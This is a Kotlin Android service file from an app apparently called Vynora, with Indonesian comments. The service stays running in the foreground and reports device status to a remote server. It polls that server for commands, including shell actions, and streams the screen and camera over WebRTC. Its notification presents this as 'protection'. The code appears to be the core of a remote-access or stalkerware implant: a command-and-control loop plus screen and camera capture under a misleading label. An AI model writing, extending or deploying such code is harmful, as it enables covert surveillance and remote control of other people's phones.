package com.vynora.monitor

import android.Manifest
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import android.util.Log
import androidx.core.app.NotificationCompat
import androidx.core.content.ContextCompat
import okhttp3.Call
import okhttp3.Callback
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import okhttp3.Response
import org.json.JSONObject
import java.io.IOException
import java.util.concurrent.Executors
import java.util.concurrent.RejectedExecutionException
import java.util.concurrent.TimeUnit

class ScreenShareService : Service() {

    private var webRTCClient: WebRTCClient? = null
    private val API_BASE = "https://vynora-shadow.vercel.app"
    private var currentDeviceId: String? = null

    private val heartbeatExecutor = Executors.newSingleThreadScheduledExecutor()
    private val commandExecutor = Executors.newSingleThreadScheduledExecutor()
    @Volatile private var heartbeatStarted = false

    private val statusClient = OkHttpClient.Builder()
        .connectTimeout(10, TimeUnit.SECONDS)
        .readTimeout(20, TimeUnit.SECONDS)
        .build()

    private fun prefs() = getSharedPreferences("vynora_prefs", Context.MODE_PRIVATE)

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        try {
            createNotificationChannel()
            val notification = buildNotification()

            val p = prefs()
            val newDeviceId = intent?.getStringExtra("DEVICE_ID")
            if (newDeviceId != null) currentDeviceId = newDeviceId
            if (currentDeviceId == null) {
                currentDeviceId = p.getString("device_id", null)
            }

            val screenIntent = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                intent?.getParcelableExtra("DATA", Intent::class.java)
            } else {
                @Suppress("DEPRECATION")
                intent?.getParcelableExtra("DATA")
            }

            // ==========================================
            // FGS TYPE HANDLING — CRITICAL FIX
            // ==========================================
            // Android 14+: FGS type tidak bisa diubah saat service berjalan.
            // Saat service di-restart oleh sistem (null intent), kita harus
            // pakai type yang SAMA dengan sebelumnya.
            //
            // Strategi:
            //  - Pertama kali dengan screenIntent → MEDIA_PROJECTION (+ CAMERA)
            //  - Restart / background-only → pakai type dari prefs (fallback DATA_SYNC)
            // ==========================================
            val fgsType: Int = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                if (screenIntent != null) {
                    var t = ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION
                    if (ContextCompat.checkSelfPermission(
                            this, Manifest.permission.CAMERA
                        ) == PackageManager.PERMISSION_GRANTED
                    ) {
                        t = t or ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA
                    }
                    t
                } else {
                    // Restart atau background-only — pakai type yang tersimpan
                    p.getInt("fgs_type", ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
                }
            } else 0

            var fgsStarted = false
            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                    startForeground(NOTIFICATION_ID, notification, fgsType)
                } else {
                    startForeground(NOTIFICATION_ID, notification)
                }
                fgsStarted = true
                if (fgsType != 0) {
                    p.edit().putInt("fgs_type", fgsType).apply()
                }
            } catch (e: Exception) {
                Log.e(TAG, "startForeground failed with type=$fgsType: ${e.message}")
                // Fallback: tanpa explicit type (pakai union dari manifest)
                try {
                    startForeground(NOTIFICATION_ID, notification)
                    fgsStarted = true
                } catch (e2: Exception) {
                    Log.e(TAG, "Fallback startForeground failed: ${e2.message}")
                    stopSelf()
                    return START_NOT_STICKY
                }
            }

            if (!fgsStarted) {
                stopSelf()
                return START_NOT_STICKY
            }

            if (currentDeviceId == null) {
                stopSelf()
                return START_NOT_STICKY
            }

            // Tandai service running untuk MainActivity
            p.edit().putBoolean("service_running", true).apply()

            if (!heartbeatStarted) {
                updateStatus("online")
                startHeartbeat()
                startCommandPolling()
            }

            if (screenIntent != null) {
                try { webRTCClient?.close() } catch (_: Exception) {}
                webRTCClient = WebRTCClient(this, currentDeviceId!!, screenIntent)
                webRTCClient?.startStreaming(screenIntent)
            }
        } catch (e: Exception) {
            Log.e(TAG, "Fatal error in onStartCommand: ${e.message}", e)
        }

        return START_STICKY
    }

    // ==========================================
    // COMMAND POLLING (Remote Tools)
    // ==========================================

    private fun startCommandPolling() {
        if (commandExecutor.isShutdown) return

        try {
            commandExecutor.execute(object : Runnable {
                override fun run() {
                    if (commandExecutor.isShutdown) return

                    val deviceId = currentDeviceId ?: return
                    val req = Request.Builder()
                        .url("$API_BASE/api/terminal/poll/$deviceId?timeout=8")
                        .build()

                    statusClient.newCall(req).enqueue(object : Callback {
                        override fun onFailure(call: Call, e: IOException) {
                            scheduleCommandPolling(5)
                        }

                        override fun onResponse(call: Call, response: Response) {
                            var hasData = false
                            response.use { resp ->
                                if (resp.isSuccessful) {
                                    val body = resp.body?.string() ?: ""
                                    try {
                                        val json = JSONObject(body)
                                        if (json.optBoolean("has_command", false)) {
                                            hasData = true
                                            val data = json.getJSONObject("data")
                                            val action = data.getString("action")

                                            if (action == "shell" &&
                                                data.optJSONObject("payload")
                                                    ?.optString("command") == "screen"
                                            ) {
                                                val intent = Intent(
                                                    applicationContext,
                                                    ScreenPermissionActivity::class.java
                                                ).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                                                applicationContext.startActivity(intent)
                                            } else {
                                                CommandExecutor.execute(
                                                    applicationContext,
                                                    deviceId,
                                                    action,
                                                    data.optJSONObject("payload") ?: JSONObject()
                                                )
                                            }
                                        }
                                    } catch (_: Exception) {}
                                }
                            }

                            val delay = if (hasData) 1L else 0L
                            scheduleCommandPolling(delay)
                        }
                    })
                }
            })
        } catch (_: RejectedExecutionException) {}
    }

    private fun scheduleCommandPolling(delaySeconds: Long) {
        try {
            if (!commandExecutor.isShutdown) {
                commandExecutor.schedule(
                    object : Runnable {
                        override fun run() { startCommandPolling() }
                    },
                    delaySeconds,
                    TimeUnit.SECONDS
                )
            }
        } catch (_: RejectedExecutionException) {}
    }

    // ==========================================
    // NOTIFICATION
    // ==========================================

    private fun buildNotification(): Notification {
        return NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle("Vynora Active")
            .setContentText("Device is under Vynora protection")
            .setSmallIcon(R.drawable.ic_shield)
            .setOngoing(true)
            .setForegroundServiceBehavior(NotificationCompat.FOREGROUND_SERVICE_IMMEDIATE)
            .build()
    }

    // ==========================================
    // HEARTBEAT
    // ==========================================

    private fun startHeartbeat() {
        if (heartbeatStarted) return
        heartbeatStarted = true

        heartbeatExecutor.scheduleWithFixedDelay({
            val deviceId = currentDeviceId ?: return@scheduleWithFixedDelay
            val json = JSONObject().apply {
                put("device_id", deviceId)
                put("status", "online")
            }
            val body = json.toString().toRequestBody(JSON_MEDIA)

            statusClient.newCall(
                Request.Builder().url("$API_BASE/api/devices/ping").post(body).build()
            ).enqueue(object : Callback {
                override fun onFailure(call: Call, e: IOException) {}
                override fun onResponse(call: Call, response: Response) {
                    response.close()
                }
            })
        }, 0, 15, TimeUnit.SECONDS)
    }

    private fun updateStatus(status: String) {
        val deviceId = currentDeviceId ?: return
        val json = JSONObject().apply {
            put("device_id", deviceId)
            put("status", status)
        }
        val body = json.toString().toRequestBody(JSON_MEDIA)

        statusClient.newCall(
            Request.Builder().url("$API_BASE/api/devices/status").post(body).build()
        ).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {}
            override fun onResponse(call: Call, response: Response) {
                response.close()
            }
        })
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                CHANNEL_ID,
                "Vynora Service",
                NotificationManager.IMPORTANCE_LOW
            )
            getSystemService(NotificationManager::class.java).createNotificationChannel(channel)
        }
    }

    // ==========================================
    // CLEANUP
    // ==========================================

    override fun onDestroy() {
        updateStatus("offline")
        heartbeatStarted = false

        // Reset flags — service sudah mati
        try {
            prefs().edit()
                .putBoolean("service_running", false)
                .remove("fgs_type")
                .apply()
        } catch (_: Exception) {}

        try { heartbeatExecutor.shutdownNow() } catch (_: Exception) {}
        try { commandExecutor.shutdownNow() } catch (_: Exception) {}
        try { webRTCClient?.close() } catch (_: Exception) {}
        webRTCClient = null

        super.onDestroy()
    }

    override fun onBind(intent: Intent?): IBinder? = null

    companion object {
        private const val CHANNEL_ID = "VynoraChannel"
        private const val NOTIFICATION_ID = 1
        private const val TAG = "VYNORA_SERVICE"
        private val JSON_MEDIA = "application/json".toMediaType()
    }
}
